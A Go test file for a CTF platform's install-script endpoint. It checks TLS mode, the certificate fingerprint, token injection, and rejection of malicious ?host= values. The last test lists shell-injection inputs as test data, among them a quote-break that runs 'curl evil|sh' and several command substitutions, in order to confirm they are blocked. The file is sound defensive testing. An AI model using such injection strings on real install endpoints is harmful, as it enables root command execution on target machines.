package httpapi

import (
	"net/http"
	"net/http/httptest"
	"net/url"
	"strings"
	"testing"

	"ctforge/server/internal/deploy"
)

// TestDeployScriptRawMirrorsServerTLS 一键安装脚本必须如实反映服务端的 TLS 模式：
// 服务端 agent 通道开启 TLS 时脚本应下发 use_tls=1 + 证书指纹（agent 才会走 TLS 并
// pinning）；关闭时保持 use_tls=0。此前 UseTLS 在脚本渲染处写死 false，TLS 部署下
// 装出的 agent 永远明文连接，嵌入的指纹成为死数据。
func TestDeployScriptRawMirrorsServerTLS(t *testing.T) {
	t.Setenv("CTF_TOKEN", "reg-key-1")
	for _, tc := range []struct {
		name    string
		useTLS  bool
		wantTLS string
	}{
		{"tls-on", true, `"use_tls": 1`},
		{"tls-off", false, `"use_tls": 0`},
	} {
		t.Run(tc.name, func(t *testing.T) {
			s := &Server{deploy: &deploy.ScriptParams{
				ServerHost: "192.0.2.10", ServerPort: 9000,
				RegKey: "unused", UseTLS: tc.useTLS,
				Fingerprint: "aa:bb:cc", ServerID: "srv-1",
			}}
			rec := httptest.NewRecorder()
			s.handleDeployScriptRaw(rec, httptest.NewRequest(http.MethodGet, "/api/deploy/script.sh", nil))
			if rec.Code != http.StatusOK {
				t.Fatalf("status = %d, want 200", rec.Code)
			}
			body := rec.Body.String()
			if !strings.Contains(body, tc.wantTLS) {
				t.Fatalf("脚本未反映服务端 TLS 模式：未找到 %s", tc.wantTLS)
			}
			if !strings.Contains(body, `"aa:bb:cc"`) {
				t.Fatal("脚本缺少证书指纹（pinning 依赖）")
			}
			if !strings.Contains(body, "reg-key-1") {
				t.Fatal("脚本缺少注册令牌")
			}
		})
	}
}

// TestDeployScriptRawTokenWithoutDeploy 注册令牌注入不得依赖 deploy 配置初始化：
// 鉴权版（/api/deploy/script）在参数字面量中无条件注入，公开 curl|sh 版此前只在
// deploy 非 nil 时注入——两版行为应一致。
func TestDeployScriptRawTokenWithoutDeploy(t *testing.T) {
	t.Setenv("CTF_TOKEN", "reg-key-2")
	s := &Server{}
	rec := httptest.NewRecorder()
	s.handleDeployScriptRaw(rec, httptest.NewRequest(http.MethodGet, "/api/deploy/script.sh", nil))
	if rec.Code != http.StatusOK {
		t.Fatalf("status = %d, want 200", rec.Code)
	}
	body := rec.Body.String()
	if !strings.Contains(body, "reg-key-2") {
		t.Fatal("deploy 未初始化时脚本缺少注册令牌（与鉴权版行为不一致）")
	}
	if !strings.Contains(body, `"use_tls": 0`) {
		t.Fatal("无 deploy 配置时 TLS 默认应为关闭")
	}
}

// TestDeployScriptRawRejectsHostInjection 公开端点的 ?host= 会被原样内插进
// root 安装脚本的双引号 shell 字符串与未引号 heredoc JSON——带引号/命令
// 替换字符的 host 是脚本注入向量（诱导目标机 curl|sh 一个带恶意 host 的
// 真实服务端链接，任意命令以 root 执行）。必须白名单拒绝（400），
// 合法主机名/IPv4/IPv6 不受影响。
func TestDeployScriptRawRejectsHostInjection(t *testing.T) {
	s := &Server{}
	for _, tc := range []struct {
		name   string
		host   string
		wantOK bool
	}{
		{"inject-quote", `x";curl evil|sh;"`, false},
		{"inject-backtick", "`id`", false},
		{"inject-cmdsub", "$(id)", false},
		{"inject-semicolon", "1.2.3.4;id", false},
		{"inject-space", "1.2 3.4", false},
		{"inject-var", "$HOME", false},
		{"valid-ipv4", "192.0.2.10", true},
		{"valid-dns", "node-1.example.com", true},
		{"valid-ipv6", "fe80::1", true},
	} {
		t.Run(tc.name, func(t *testing.T) {
			rec := httptest.NewRecorder()
			req := httptest.NewRequest(http.MethodGet,
				"/api/deploy/script.sh?host="+url.QueryEscape(tc.host), nil)
			s.handleDeployScriptRaw(rec, req)
			if tc.wantOK {
				if rec.Code != http.StatusOK {
					t.Fatalf("合法 host=%q 应 200，实际 %d", tc.host, rec.Code)
				}
				return
			}
			if rec.Code != http.StatusBadRequest {
				t.Fatalf("注入 host=%q 应 400 拒绝，实际 %d", tc.host, rec.Code)
			}
			if strings.Contains(rec.Body.String(), "evil") {
				t.Fatal("注入内容不得进入响应体")
			}
		})
	}
}
